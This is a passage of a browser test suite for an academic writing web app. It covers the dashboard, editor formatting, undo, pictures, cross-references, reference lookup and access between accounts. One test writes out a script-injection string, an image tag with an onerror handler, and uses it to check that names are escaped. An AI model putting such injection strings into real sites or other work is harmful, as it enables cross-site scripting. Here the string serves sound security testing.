/**
 * Every screen, the way a person goes through it by hand: each button of the
 * editor, files in and out, a phone, a long thesis, the emailed sign-in link,
 * and code hidden in names. In a real browser (scripts/test-kit/browser.mjs).
 * What app.test.mjs already covers is not repeated here.
 * Needs Chrome or Edge. Run with `npm run test:screens`.
 */
import { after, describe } from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { startApp } from './test-kit/browser.mjs';
import { makeSigner } from './test-kit/certificate.mjs';
import { FIREBASE_PROJECT } from './test-kit/server.mjs';

const app = await startApp('screens', {
  // A made-up Firebase project. No request ever reaches the real one: the browser has no way out.
  VITE_FIREBASE_API_KEY: 'only-for-the-tests',
  VITE_FIREBASE_AUTH_DOMAIN: 'sign-in.example.test',
  VITE_FIREBASE_PROJECT_ID: FIREBASE_PROJECT,
  VITE_FIREBASE_APP_ID: '1:1:web:1',
});
after(() => app.close());

const member = app.test('member');
const visitor = app.test('person');

const LONG_NAME = 'A very long name for a document that goes on and on';
const URDU = 'پانی کے معیار کا جائزہ';
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');

const PAGES = ['/dashboard', '/documents', '/editor', '/version', '/create-document', '/create-folder', '/upload', '/settings', '/storage', '/share', '/set-password', '/features', '/pricing', '/help'];
const DIALOGS = [['/documents', 'Delete Chapter one'], ['/settings', 'Close account'], ['/version', 'Create snapshot'], ['/share', 'Show QR code'], ['/help', '.help-quick-card'], ['/dashboard', 'Log out']]; // and what opens them
const stored = (page, id) => page.run(async (doc) => window.parts('storage/documents').getDocument(doc), id);
const titles = (page) => page.run(async () => (await window.parts('storage/documents').listDocuments()).map(({ title }) => title));
const openId = (page) => page.run(() => new URLSearchParams(location.search).get('doc'));
const inside = (page) => page.run(() => document.querySelector('.ProseMirror').innerHTML);
/** Goes to a page and waits until it is drawn. */
async function visit(page, address) {
  await page.go(address);
  await page.waitFor((to) => location.pathname === to && !document.querySelector('.account-gate') && document.querySelector('#root')?.innerText.trim().length > 40, address);
}
const tab = (page, name) => page.click(name === 'File' ? '.editor-file-tab' : name);
/** Opens the File menu and picks one of its lines. */
async function file(page, item) {
  await page.click('.editor-file-tab');
  await page.waitFor(() => document.querySelector('.editor-file-menu'));
  await page.click(item);
}
/** Opens another document: from the list, because a new ?doc= alone does not open one. */
async function editNext(page, id) {
  await page.go('/documents');
  await page.waitFor(() => document.querySelector('.docs-card'));
  await page.edit(id);
}
const saved = (page) => page.waitFor(() => document.querySelector('.editor-save-line.is-saved'));

/* ---------------------------------------------------------------------------
   The front page, the dashboard and the create pages
   ------------------------------------------------------------------------- */

describe('first screens', { concurrency: 4 }, () => {
  visitor('scrolling the front page shows every part, and no part lies over another', async (page) => {
    await page.open('/');
    await page.run(async () => {
      for (let y = 0; y < document.documentElement.scrollHeight; y += 300) {
        scrollTo({ top: y, behavior: 'instant' });
        // Two pictures drawn, and not only some time gone: a busy computer draws none in between.
        for (let i = 0; i < 2; i += 1) await new Promise((resolve) => { requestAnimationFrame(resolve); });
        await new Promise((resolve) => { setTimeout(resolve, 40); });
      }
    });
    await page.waitFor(() => document.querySelectorAll('.reveal').length > 5 && [...document.querySelectorAll('.reveal')].every((node) => getComputedStyle(node).opacity === '1'));
    const over = await page.run(() => {
      const parts = [...document.querySelectorAll('section')].filter((node) => !node.parentElement.closest('section') && node.offsetHeight);
      return parts.slice(1).filter((part, at) => part.getBoundingClientRect().top < parts[at].getBoundingClientRect().bottom - 1).map((part) => part.className);
    });
    assert.deepEqual(over, []);
    const below = () => page.run(() => document.documentElement.scrollHeight - document.querySelector('footer').getBoundingClientRect().bottom - scrollY);
    assert.ok(Math.abs(await below()) <= 1, `${await below()}px of nothing below the footer`);
    assert.deepEqual(page.errors, []);
  });

  member('each tile of the dashboard opens its own page', async (page) => {
    const id = await page.seed('Chapter one');
    for (const [name, title] of [['Create document', 'New document'], ['Upload / drop', 'Upload'], ['Create folder', 'New folder'], ['Edit document', 'Choose a document']]) {
      await page.go('/dashboard');
      await page.click(name);
      await page.waitFor((wanted) => document.title.startsWith(wanted), title);
    }
    await page.sees('Chapter one');
    assert.ok(id);
  });

  member('a file dropped on the dashboard opens as a document', async (page) => {
    await page.drop('.dash-action[class], button:has(+ *)', 'nothing.txt', 'x').catch(() => {});
    await page.waitFor(() => [...document.querySelectorAll('button')].some((node) => {
      if (!/upload \/ drop/i.test(node.innerText)) return false;
      node.id = 'drop-tile';
      return true;
    }));
    await page.drop('#drop-tile', 'Field notes.md', '# Field notes\n\nThe **river** was low.');
    await page.at('/editor');
    await page.sees('The river was low.');
    assert.ok((await titles(page)).includes('Field notes'));
    assert.match((await stored(page, await openId(page))).content, /<h1[^>]*>Field notes<\/h1><p[^>]*>The <strong>river<\/strong> was low\.<\/p>/);
  });

  member('the dashboard list: Filter goes through the stages, View all shows the rest', async (page) => {
    for (let i = 1; i <= 8; i += 1) await page.seed(`Paper ${i}`, i < 6 ? '<p>Some words.</p>' : '');
    await page.run(async () => {
      const { listDocuments, setDocumentStatus } = window.parts('storage/documents');
      await setDocumentStatus((await listDocuments()).find(({ title }) => title === 'Paper 1').id, 'done');
    });
    await page.go('/documents');
    await page.go('/dashboard');
    const rows = () => page.run(() => [...document.querySelectorAll('.dash-row-title')].map((node) => node.innerText));
    await page.waitFor(() => document.querySelectorAll('.dash-row-title').length >= 3);
    const few = await rows();
    assert.ok(few.length < 8, `${few.length} at first`);
    await page.click('View all');
    await page.waitFor(() => document.querySelectorAll('.dash-row-title').length === 8);
    await page.click('Show less');
    await page.waitFor((count) => document.querySelectorAll('.dash-row-title').length === count, few.length);
    const seen = new Set();
    for (let i = 0; i < 4; i += 1) {
      await page.click('.dash-uploads-tools button');
      seen.add(await page.run(() => document.querySelector('.dash-uploads-tools button').innerText.trim()));
    }
    assert.ok(seen.has('Filter') && seen.size === 4, [...seen].join(', '));
    while (await page.run(() => document.querySelector('.dash-uploads-tools button').innerText.trim()) !== 'Done') await page.click('.dash-uploads-tools button');
    await page.waitFor(() => document.querySelectorAll('.dash-row-title').length === 1);
    assert.deepEqual(await rows(), ['Paper 1']);
  });

  member('the storage card shows a real size and opens the Storage page', async (page) => {
    await page.seed('Chapter one', `<p>${'word '.repeat(4000)}</p>`);
    await page.go('/documents');
    await page.go('/dashboard');
    await page.waitFor(() => /\d+(\.\d+)?\s*(KB|MB|GB)/.test(document.querySelector('.dash-storage')?.innerText ?? ''));
    await page.click('.dash-storage .dash-link-btn');
    await page.at('/storage');
  });

  member('a document or a folder without a name cannot be made', async (page) => {
    for (const [address, field, button] of [['/create-document', '#newdoc-name', '.newdoc-primary'], ['/create-folder', '#folder-name', '.folder-primary']]) {
      await page.go(address);
      const off = () => page.run((selector) => document.querySelector(selector).disabled, button);
      await page.waitFor((selector) => document.querySelector(selector), button);
      assert.equal(await off(), true, `${address}, empty`);
      await page.fill(field, '     ');
      assert.equal(await off(), true, `${address}, only spaces`);
      await page.fill(field, 'A name');
      assert.equal(await off(), false, address);
    }
  });

  member('long, Urdu and code-like names are kept, and shown as plain letters everywhere', async (page) => {
    const code = '<img src=x onerror="window.hacked=1">';
    await page.go('/create-document');
    await page.waitFor(() => document.activeElement?.id === 'newdoc-name');
    await page.fill('#newdoc-name', `${LONG_NAME} and on until nobody reads it any more`);
    await page.click('.newdoc-primary');
    await page.at('/editor');
    const long = (await titles(page))[0];
    assert.equal(long, `${LONG_NAME} and on until nobody reads it any more`.slice(0, 64));
    await page.seed(URDU, '<p>متن</p>');
    const id = await page.seed(code, `<p>${code.replace(/</g, '&lt;')}</p>`, { type: code });
    await page.run(async (name) => { await window.parts('storage/folders').createFolder({ name }); }, code);
    await page.run(async (doc, label) => { await window.parts('storage/versions').createVersion(doc, { label }); }, id, code);
    for (const address of ['/dashboard', '/documents', `/editor?doc=${id}`, `/version?doc=${id}`, `/share?doc=${id}`, '/storage', '/edit', '/create-document']) {
      await page.go(address);
      await page.waitFor((name) => (document.body.innerText + [...document.querySelectorAll('option')].map(({ text }) => text).join()).includes(name) || /storage/.test(location.pathname), code);
      const over = await page.run(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      assert.ok(over <= 1, `${address} is ${over}px too wide`);
    }
    await page.go('/documents');
    await page.sees(URDU);
    assert.equal(await page.run(() => window.hacked), undefined);
    assert.equal(await page.run(() => document.querySelectorAll('img[src="x"]').length), 0);
  });

  member('deleting a document asks first, and it is still gone after a reload', async (page) => {
    await page.seed('Going', '<p>Words.</p>');
    await page.seed('Staying', '<p>Words.</p>');
    await page.go('/documents');
    // Only the red button deletes: not the second click of a double click, Enter, Esc or the Back button.
    const closes = () => page.waitFor(() => !document.querySelector('.ask-dialog'));
    await page.click('[aria-label="Delete Going"]', { times: 2 });
    await page.asked(/“Going” and its saved versions/, false);
    await page.click('[aria-label="Delete Going"]');
    await page.waitFor(() => document.activeElement?.innerText === 'Cancel');
    await page.press('Enter');
    await closes();
    assert.equal(await page.run(() => document.activeElement?.getAttribute('aria-label')), 'Delete Going', 'back where it was');
    await page.click('[aria-label="Delete Going"]');
    await page.waitFor(() => document.querySelector('.ask-dialog'));
    await page.press('Escape');
    await closes();
    await page.go('/dashboard');
    await page.go('/documents');
    await page.click('[aria-label="Delete Going"]');
    await page.waitFor(() => document.querySelector('.ask-dialog'));
    await page.run(() => history.back());
    await page.at('/dashboard');
    await closes();
    await page.go('/documents');
    assert.equal((await titles(page)).length, 2);
    await page.click('[aria-label="Delete Going"]');
    await page.asked(/“Going” and its saved versions/);
    await page.waitFor(() => !document.querySelector('[aria-label="Delete Going"]'));
    await page.reload();
    await page.sees('Staying');
    assert.deepEqual(await titles(page), ['Staying']);
  });

  member('ten documents with long names: no card lies over another, and no word sticks out', async (page) => {
    for (let i = 1; i <= 10; i += 1) await page.seed(i % 2 ? `${LONG_NAME} number ${i}` : `Averyveryverylongwordwithoutanyspaceinit${'x'.repeat(20)}${i}`);
    for (const width of [1440, 768, 375]) {
      await page.resize(width);
      for (const [address, box] of [['/documents', '.docs-card'], ['/dashboard', '.dash-row-main']]) {
        await page.go(address);
        await page.waitFor((selector) => document.querySelectorAll(selector).length >= 3, box);
        const wrong = await page.run((selector) => {
          const boxes = [...document.querySelectorAll(selector)].map((node) => [node, node.getBoundingClientRect()]);
          const bad = [];
          boxes.forEach(([node, a], at) => {
            for (const [, b] of boxes.slice(at + 1)) {
              if (Math.min(a.right, b.right) - Math.max(a.left, b.left) > 1 && Math.min(a.bottom, b.bottom) - Math.max(a.top, b.top) > 1) bad.push('two lie over each other');
            }
            for (const part of node.querySelectorAll('*')) if (part.getBoundingClientRect().right > a.right + 1) bad.push(`${part.className} sticks out`);
          });
          return [...new Set(bad)];
        }, box);
        assert.deepEqual(wrong, [], `${address}, ${width} wide`);
      }
    }
  });

  member('every page opens by its own address, and again after a reload', async (page) => {
    for (const address of PAGES) {
      await page.open(address);
      await page.at(address);
      await page.waitFor(() => !document.querySelector('.account-gate') && document.querySelector('#root').innerText.trim().length > 40);
      assert.equal(await page.run(() => /page not found/i.test(document.title)), false, address);
    }
  });

  visitor('leaving in the first moments of a first visit does not keep the next page waiting for its storage', async (page) => {
    await page.open('/login');
    // Databases that are still being made when the page is left. How far each one gets is chance, so there are many.
    await page.run(() => {
      for (let i = 0; i < 40; i += 1) {
        const making = indexedDB.open(`half-made-${i}`);
        making.onupgradeneeded = () => { making.result.createObjectStore('rows'); };
      }
      location.href = '/signup';
    });
    await page.waitFor(() => location.pathname === '/signup' && document.querySelector('#root')?.childElementCount);
    const held = await page.run(async () => {
      const names = Array.from({ length: 40 }, (_, i) => `half-made-${i}`);
      const free = new Set();
      for (const name of names) indexedDB.open(name).onsuccess = () => free.add(name);
      for (let i = 0; i < 80 && free.size < names.length; i += 1) await new Promise((resolve) => { setTimeout(resolve, 100); });
      return names.filter((name) => !free.has(name));
    });
    assert.deepEqual(held, []);
  });

  member('the address of a document opens nothing for another account', async (page, open) => {
    const id = await page.seed('Only mine', '<p>The hidden sentence.</p>');
    await page.waitFor(async () => (await window.parts('storage/db').db.syncQueue.count()) === 0);
    const other = await open('member', 'Somebody Else');
    await other.open(`/editor?doc=${id}`);
    await other.waitFor(() => document.querySelector('.editor-workspace'));
    await other.run(() => new Promise((resolve) => { setTimeout(resolve, 700); }));
    assert.ok(!/Only mine|hidden sentence/.test(await other.run(() => document.documentElement.innerText + [...document.querySelectorAll('option')].map(({ text }) => text).join())));
  });
});

/* ---------------------------------------------------------------------------
   Writing
   ------------------------------------------------------------------------- */

describe('writing', { concurrency: 4 }, () => {
  member('closing the tab right after typing asks first; once saved it does not', async (page) => {
    await page.edit(await page.seed('A', '<p>Start.</p>'));
    const asks = () => page.run(() => !window.dispatchEvent(new Event('beforeunload', { cancelable: true })));
    await saved(page);
    assert.equal(await asks(), false);
    await page.click('.ProseMirror');
    await page.type(' More.');
    assert.equal(await asks(), true);
    await saved(page);
    assert.equal(await asks(), false);
  });

  member('typing fast loses no letter, and the page answers in between', async (page) => {
    const id = await page.seed('A', '<p></p>');
    await page.edit(id);
    await page.click('.ProseMirror');
    await page.run(() => {
      window.longest = 0;
      let last = performance.now();
      const beat = () => { const now = performance.now(); window.longest = Math.max(window.longest, now - last); last = now; requestAnimationFrame(beat); };
      requestAnimationFrame(beat);
    });
    const text = 'the quick brown fox jumps over the lazy dog while forty students answer nine questions about water '.repeat(6);
    for (const letter of text) await page.press(letter);
    await saved(page);
    assert.equal((await page.text()).trim(), text.trim());
    assert.equal((await stored(page, id)).content, `<p>${text.trimEnd()} </p>`);
    const longest = await page.run(() => window.longest);
    assert.ok(longest < 1500, `the page stood still for ${Math.round(longest)} ms`);
  });

  member('the letter buttons work, and look pressed while the cursor is in such a word', async (page) => {
    await page.edit(await page.seed('A', '<p>alpha beta gamma delta epsilon zeta</p>'));
    const buttons = { alpha: ['Bold (Ctrl+B)', 'strong'], beta: ['Italic (Ctrl+I)', 'em'], gamma: ['Underline (Ctrl+U)', 'u'], delta: ['Strikethrough', 's'], epsilon: ['Subscript', 'sub'], zeta: ['Superscript', 'sup'] };
    const pressed = (name) => page.run((label) => document.querySelector(`button[aria-label="${label}"]`).getAttribute('aria-pressed'), name);
    for (const [word, [name, tag]] of Object.entries(buttons)) {
      await page.select(word);
      assert.equal(await pressed(name), 'false', name);
      await page.click(`[aria-label="${name}"]`);
      await page.waitFor((kind, text) => document.querySelector(`.ProseMirror ${kind}`)?.innerText === text, tag, word);
      await page.waitFor((label) => document.querySelector(`button[aria-label="${label}"]`).getAttribute('aria-pressed') === 'true', name);
    }
    await page.select('alpha');
    await page.click('[aria-label="Bold (Ctrl+B)"]');
    await page.waitFor(() => !document.querySelector('.ProseMirror strong'));
  });

  member('font, size, colour and highlight are the same after a reload', async (page) => {
    await page.edit(await page.seed('A', '<p>alpha beta gamma delta</p>'));
    await page.select('alpha');
    await page.click('[title="Font"]');
    await page.click('Verdana');
    await page.select('beta');
    await page.fill('#hr-font-size', '22');
    await page.press('Enter');
    await page.select('gamma');
    await page.click('[title="Font colours"]');
    await page.click('.hr-colors .hr-swatch-grid:last-child .hr-swatch:nth-child(2)');
    await page.select('delta');
    await page.click('[title="Text highlight colour"]');
    await page.waitFor(() => document.querySelector('.ProseMirror mark'));
    const looks = () => page.run(() => {
      const of = (word) => {
        const walker = document.createTreeWalker(document.querySelector('.ProseMirror'), NodeFilter.SHOW_TEXT);
        while (walker.nextNode()) if (walker.currentNode.data.includes(word)) { const { fontFamily, fontSize, color, backgroundColor } = getComputedStyle(walker.currentNode.parentElement); return { fontFamily, fontSize, color, backgroundColor }; }
        return null;
      };
      return ['alpha', 'beta', 'gamma', 'delta'].map(of);
    });
    const [alpha, beta, gamma, delta] = await looks();
    assert.match(alpha.fontFamily, /^Verdana/);
    assert.doesNotMatch(beta.fontFamily, /^Verdana/);
    assert.notEqual(beta.fontSize, alpha.fontSize);
    assert.notEqual(gamma.color, alpha.color);
    assert.notEqual(delta.backgroundColor, alpha.backgroundColor);
    await saved(page);
    await page.reload();
    await page.waitFor(() => document.querySelector('.ProseMirror mark'));
    assert.deepEqual(await looks(), [alpha, beta, gamma, delta]);
  });

  member('all four alignments, line spacing and both indents', async (page) => {
    await page.edit(await page.seed('A', '<p>The only paragraph.</p>'));
    await page.select('only');
    const style = (key) => page.run((name) => getComputedStyle(document.querySelector('.ProseMirror p'))[name], key);
    for (const [name, value] of [['Center', 'center'], ['Align right', 'right'], ['Justify', 'justify'], ['Align left', 'left']]) {
      await page.click(`[aria-label="${name}"]`);
      await page.waitFor((wanted) => [wanted, wanted === 'left' && 'start'].includes(getComputedStyle(document.querySelector('.ProseMirror p')).textAlign), value);
    }
    const before = parseFloat(await style('lineHeight'));
    await page.click('[title="Line and paragraph spacing"]');
    await page.click('2.0');
    await page.waitFor((old) => parseFloat(getComputedStyle(document.querySelector('.ProseMirror p')).lineHeight) > old * 1.1, before);
    const left = () => page.run(() => { const node = document.querySelector('.ProseMirror p'); const range = document.createRange(); range.selectNodeContents(node); return Math.round(range.getBoundingClientRect().left); });
    const start = await left();
    await page.click('Increase indent');
    await page.waitFor((old) => { const range = document.createRange(); range.selectNodeContents(document.querySelector('.ProseMirror p')); return range.getBoundingClientRect().left > old + 5; }, start);
    await page.click('Decrease indent');
    await page.waitFor((old) => { const range = document.createRange(); range.selectNodeContents(document.querySelector('.ProseMirror p')); return Math.abs(range.getBoundingClientRect().left - old) < 2; }, start);
  });

  member('Format Painter gives one word the look of another', async (page) => {
    await page.edit(await page.seed('A', '<p><strong><em>source</em></strong> and target</p>'));
    await page.select('source');
    await page.click('Format Painter');
    await page.sees('select the text to apply');
    await page.select('target');
    await page.run(() => document.querySelector('.ProseMirror').dispatchEvent(new MouseEvent('mouseup', { bubbles: true })));
    await page.waitFor(() => /<strong><em>target<\/em><\/strong>|<em><strong>target/.test(document.querySelector('.ProseMirror').innerHTML));
    assert.match(await inside(page), / and /, 'the words in between are as they were');
    await page.click('Format Painter');
    await page.press('Escape');
    await page.waitFor(() => !document.querySelector('.is-format-painting'));
  });

  member('Ctrl+Z goes back step by step, and Ctrl+Y forward again in the same order', async (page) => {
    await page.edit(await page.seed('A', '<p>one two three</p>'));
    const states = [await inside(page)];
    for (const [word, keys] of [['one', 'Control+b'], ['two', 'Control+i'], ['three', 'Control+u']]) {
      await page.select(word);
      await page.press(keys);
      await page.run(() => new Promise((resolve) => { setTimeout(resolve, 700); })); // two changes within half a second are one step
      states.push(await inside(page));
    }
    assert.equal(new Set(states).size, 4);
    const is = (html) => page.waitFor((wanted) => document.querySelector('.ProseMirror').innerHTML === wanted, html);
    for (const wanted of [states[2], states[1], states[0]]) { await page.press('Control+z'); await is(wanted); }
    for (const wanted of [states[1], states[2], states[3]]) { await page.press('Control+y'); await is(wanted); }
    await page.click('[aria-label="Undo"]');
    await is(states[2]);
    await page.click('[aria-label="Redo"]');
    await is(states[3]);
  });

  member('zoom, Focus mode, guides and the wide page change the view and not the text', async (page) => {
    const id = await page.seed('A', '<h1>Title</h1><p>Some words to look at.</p>');
    await page.edit(id);
    const { content } = await stored(page, id);
    const width = () => page.run(() => Math.round(document.querySelector('.editor-paper').getBoundingClientRect().width));
    await tab(page, 'View');
    const normal = await width();
    await page.click('.editor-toolkit [aria-label="Zoom in"]');
    await page.waitFor((old) => document.querySelector('.editor-paper').getBoundingClientRect().width > old, normal);
    await page.click('.editor-toolkit [aria-label="Zoom out"]', {});
    await page.click('.editor-toolkit [aria-label="Zoom out"]', {});
    await page.waitFor((old) => document.querySelector('.editor-paper').getBoundingClientRect().width < old, normal);
    await page.click('Focus mode');
    await page.waitFor(() => document.querySelector('.is-focus-mode'));
    await page.click('Focus mode');
    await page.waitFor(() => !document.querySelector('.is-focus-mode'));
    await tab(page, 'Layout');
    await page.click('Show layout guides');
    await page.waitFor(() => document.querySelector('.editor-paper.has-guides'));
    const narrow = await width();
    await page.click('Wide');
    await page.waitFor((old) => document.querySelector('.editor-paper').getBoundingClientRect().width > old, narrow);
    await page.click('Standard');
    await page.waitFor((old) => Math.abs(document.querySelector('.editor-paper').getBoundingClientRect().width - old) < 2, narrow);
    await saved(page);
    assert.equal((await stored(page, id)).content, content);
  });

  member('every button of every tab can be pressed, and none gives an error', async (page) => {
    const text = '<h1>Methods</h1><p>We asked forty people in Lahore about water.</p><ul><li><p>one</p></li><li><p>two</p></li></ul><p>The end.</p>';
    const pressed = [];
    for (const name of ['Home', 'Insert', 'Layout', 'References', 'Review', 'View', 'AI Tools']) {
      await editNext(page, await page.seed(`For ${name}`, text));
      await tab(page, name);
      const count = await page.run(() => document.querySelectorAll('.editor-toolkit button').length);
      assert.ok(count > 0, name);
      for (let nth = 0; nth < count; nth += 1) {
        // Some buttons change the text or take it away: every one begins with the same page.
        await page.run((html) => { document.querySelector('.ProseMirror').editor.commands.setContent(html); }, text);
        await page.select('forty people');
        const label = await page.run((at) => {
          const button = document.querySelectorAll('.editor-toolkit button')[at];
          if (!button || button.disabled) return null;
          button.dispatchEvent(new MouseEvent('mousedown', { bubbles: true, cancelable: true }));
          button.click();
          return button.ariaLabel || button.title || button.innerText;
        }, nth);
        if (!label) continue;
        pressed.push(label);
        await page.run(() => new Promise((resolve) => { setTimeout(resolve, 60); }));
        // A menu, a dialog or the find bar that opened is closed again.
        await page.press('Escape');
        await page.run(() => { document.querySelector('[role="dialog"] [aria-label="Close dialog"], .editor-findbar [aria-label="Close find bar"]')?.click(); });
        await page.waitFor(() => !document.querySelector('[role="dialog"]') && !document.querySelector('.hr-menu'));
        assert.deepEqual(page.errors, [], `after “${label}” on ${name}`);
        if (await page.run(() => document.querySelector('.editor-workspace').classList.contains('is-focus-mode'))) await page.run(() => document.querySelector('.editor-toolkit [aria-label="Focus mode"]').click());
      }
      await saved(page);
    }
    assert.ok(pressed.length > 60, `${pressed.length} buttons were pressed`);
  });

  member('every line of the File menu does something', async (page) => {
    const id = await page.seed('Chapter one', '<p>Words.</p>');
    await page.seed('Chapter two', '<p>Other words.</p>');
    await page.edit(id);
    await file(page, 'Open recent');
    await page.click('.editor-file-menu-sub button');
    await page.waitFor((old) => document.querySelector('.editor-document-select select').value !== old, id);
    await editNext(page, id);
    await file(page, 'Save');
    await page.sees('Document saved');
    await file(page, 'Save as…');
    await page.waitFor(() => document.querySelector('[role="dialog"]'));
    await page.press('Escape');
    await file(page, 'Save version…');
    await page.waitFor(() => document.querySelector('[role="dialog"]'));
    await page.press('Escape');
    await file(page, 'Make a copy');
    await page.waitFor(async () => (await window.parts('storage/documents').listDocuments()).length === 3);
    await file(page, 'New document');
    await page.waitFor(() => document.querySelector('[role="dialog"]'));
    await page.press('Escape');
    await file(page, 'Close editor');
    await page.at('/documents');
    assert.deepEqual(page.errors, []);
  });

  member('a picture: added, dropped and pasted, then made smaller, described and removed', async (page) => {
    await page.edit(await page.seed('A', '<p>Before the picture.</p>'));
    const count = (wanted) => page.waitFor((number) => document.querySelectorAll('.ProseMirror img[src^="data:image/"]').length === number, wanted);
    await page.select('Before');
    await page.attach('input[type=file][accept*="image"]', await app.makeFile('dot.png', PNG));
    await count(1);
    await page.drop('.ProseMirror p', 'dropped.png', PNG, 'image/png');
    await count(2);
    await page.select('Before');
    await page.run((bytes) => {
      const clipboardData = new DataTransfer();
      clipboardData.items.add(new File([Uint8Array.from(atob(bytes), (char) => char.charCodeAt(0))], 'screen.png', { type: 'image/png' }));
      document.querySelector('.ProseMirror').dispatchEvent(new ClipboardEvent('paste', { clipboardData, bubbles: true, cancelable: true }));
    }, PNG.toString('base64'));
    await count(3);
    await page.click('.ProseMirror img');
    await page.click('Picture');
    await page.click('50%');
    await page.waitFor(() => [...document.querySelectorAll('.ProseMirror img')].some((node) => /50%/.test(node.style.width + (node.getAttribute('width') ?? '') + (node.dataset.width ?? ''))));
    await page.click('Describe');
    await page.fill('#insert-dialog-value', 'A single dot');
    await page.press('Enter');
    await page.waitFor(() => document.querySelector('.ProseMirror img[alt="A single dot"]'));
    await page.click('.ProseMirror img[alt="A single dot"]');
    await page.click('Remove');
    await count(2);
    assert.equal(await page.run(() => document.querySelector('.ProseMirror img[alt="A single dot"]')), null);
  });

  member('Tab in the last cell of a table adds a row', async (page) => {
    await page.edit(await page.seed('A', '<table><tbody><tr><td><p>one</p></td><td><p>two</p></td></tr></tbody></table><p>After</p>'));
    await page.select('one');
    await page.press('Tab');
    await page.type(' more');
    assert.match(await page.run(() => document.querySelectorAll('.ProseMirror td')[1].innerText), /more/, 'Tab goes to the next cell');
    await page.press('Tab');
    await page.waitFor(() => document.querySelectorAll('.ProseMirror tr').length === 2);
  });

  member('a cross-reference to a bookmark shows its name, and a click goes there', async (page) => {
    await page.edit(await page.seed('A', `<p>We asked forty people.</p>${'<p>Filler.</p>'.repeat(60)}<p>As we said in</p>`));
    await page.select('forty');
    await tab(page, 'Insert');
    await page.click('Bookmark');
    await page.fill('#insert-dialog-value', 'Sample size');
    await page.press('Enter');
    await page.waitFor(() => !document.querySelector('[role="dialog"]'));
    await page.select('said in');
    await page.press('End');
    await tab(page, 'References');
    await page.click('Cross-reference');
    await page.click('.editor-place');
    await page.click('.dash-btn-primary');
    await page.waitFor(() => /Sample size/.test(document.querySelector('.ProseMirror [data-jump]')?.innerText ?? ''));
    await page.waitFor(() => document.querySelector('.ProseMirror p').getBoundingClientRect().bottom < 0);
    await page.click('.ProseMirror [data-jump]');
    await page.waitFor(() => { const { top, bottom } = document.querySelector('.ProseMirror p').getBoundingClientRect(); return top >= 0 && bottom <= innerHeight; });
  });

  member('a correct piece of academic writing gets no finding', async (page) => {
    // Written for this test, in the way of a published paper.
    await page.edit(await page.seed('Water in two districts', '<h1>Abstract</h1><p>Access to clean water shapes public health in every growing city. This paper reports a survey of 120 households in two districts, carried out between March and May 2024.</p>'
      + '<h1>Introduction</h1><p>Many cities replaced their oldest pipes in the last decade. Few studies have asked whether the people who drink the water noticed a change.</p>'
      + '<h1>Related Work</h1><p>Earlier surveys measured the water at the source. The present paper looks at the tap instead.</p>'
      + '<h1>Method</h1><p>We chose 60 households in each district at random from the municipal register. Trained volunteers visited every household once and recorded the source of drinking water, its cost and any illness in the previous month. All answers were stored without names.</p>'
      + '<h1>Results</h1><p>Of the 120 households, 78 used a piped supply and 42 bought bottled water. Households with a piped supply reported less illness than the others. The difference was larger in the northern district, where the pipes had been replaced two years earlier.</p>'
      + '<h1>Discussion</h1><p>The survey depends on what people remember, so mild illness may be missing. The two districts are close to each other, which limits how far the result can be applied.</p>'
      + '<h1>Conclusion</h1><p>A reliable piped supply was linked to better health in both districts. Further work should follow the same households over a full year.</p>'
      + '<h1>References</h1><p>Khan, A. (2021). Boiling water at home. Journal of Heat, 4(2), 10-19.</p>', { type: 'Research Paper' }));
    await page.waitFor(() => /Engine ready/.test(document.querySelector('.editor-statusbar')?.innerText ?? ''));
    await page.run(() => new Promise((resolve) => { setTimeout(resolve, 1200); }));
    assert.deepEqual(await page.run(() => [...document.querySelectorAll('.editor-issue-card, .editor-issue')].map((node) => node.innerText.replace(/\s+/g, ' ').slice(0, 160))), []);
  });

  member('a heading in the Structure tab brings that heading into view', async (page) => {
    await page.edit(await page.seed('A', `<h1>Introduction</h1>${'<p>Filler words here.</p>'.repeat(60)}<h1>Conclusion</h1><p>The end.</p>`));
    await page.click('.editor-review-panel button', { nth: 0 }).catch(() => {});
    if (await page.run(() => document.querySelector('.editor-workspace').classList.contains('review-hidden'))) await page.click('Show contradictions, gaps and other checks');
    await page.click('Structure');
    await page.waitFor(() => document.querySelector('[title="Go to this heading"]'));
    const last = await page.run(() => [...document.querySelectorAll('[title="Go to this heading"]')].findIndex((node) => /Conclusion/.test(node.innerText)));
    await page.click('[title="Go to this heading"]', { nth: last });
    await page.waitFor(() => { const { top, bottom } = document.querySelectorAll('.ProseMirror h1')[1].getBoundingClientRect(); return top >= 0 && bottom <= innerHeight; });
  });

  member('the online reference check: a real DOI is quiet, an invented title is reported, and only the reference is sent', async (page) => {
    const asked = [];
    await page.standIn(['https://api.crossref.org/*', 'https://doi.org/*', 'https://api.semanticscholar.org/*'], ({ url }) => {
      asked.push(decodeURIComponent(url));
      if (/works\/10\.1000/.test(decodeURIComponent(url))) return { message: { DOI: '10.1000/182', title: ['Boiling water'], author: [{ given: 'A.', family: 'Khan' }], issued: { 'date-parts': [[2021]] }, 'container-title': ['Journal of Heat'] } };
      if (/crossref/.test(url)) return { message: { items: [] } };
      return { status: 404, json: { error: 'Title match not found' } };
    });
    await page.go('/settings');
    await page.click('Checks & storage');
    await page.waitFor(() => [...document.querySelectorAll('.set-v2-switch')].some((node) => /online/i.test(node.innerText)));
    await page.run(() => [...document.querySelectorAll('.set-v2-switch')].find((node) => /online/i.test(node.innerText)).querySelector('input').click());
    await page.edit(await page.seed('A', '<p>A secret sentence about the survey [1], and more of it [2].</p><h1>References</h1><p>[1] A. Khan, "Boiling water," Journal of Heat, 2021. doi:10.1000/182</p><p>[2] B. Noone, "An entirely invented study of moon cheese," Journal of Nothing, 2020.</p>'));
    await page.sees('Reference not found online');
    const cards = await page.run(() => document.querySelector('.editor-review-panel').innerText);
    assert.equal(cards.match(/not found online/gi).length, 1);
    assert.ok(asked.length > 1);
    assert.ok(!/secret|survey/.test(asked.join(' ')), 'the text itself stays here');
  });
});

/* ---------------------------------------------------------------------------
   Files in and out
   ------------------------------------------------------------------------- */

describe('files and versions', { concurrency: 4 }, () => {
  async function importing(page, name, content) {
    await page.go('/dashboard');
    await page.go('/upload');
    await page.waitFor(() => document.querySelector('input[type=file]'));
    await page.attach('input[type=file]', await app.makeFile(name, content));
    await page.sees('ready to import');
    await page.click('Import document');
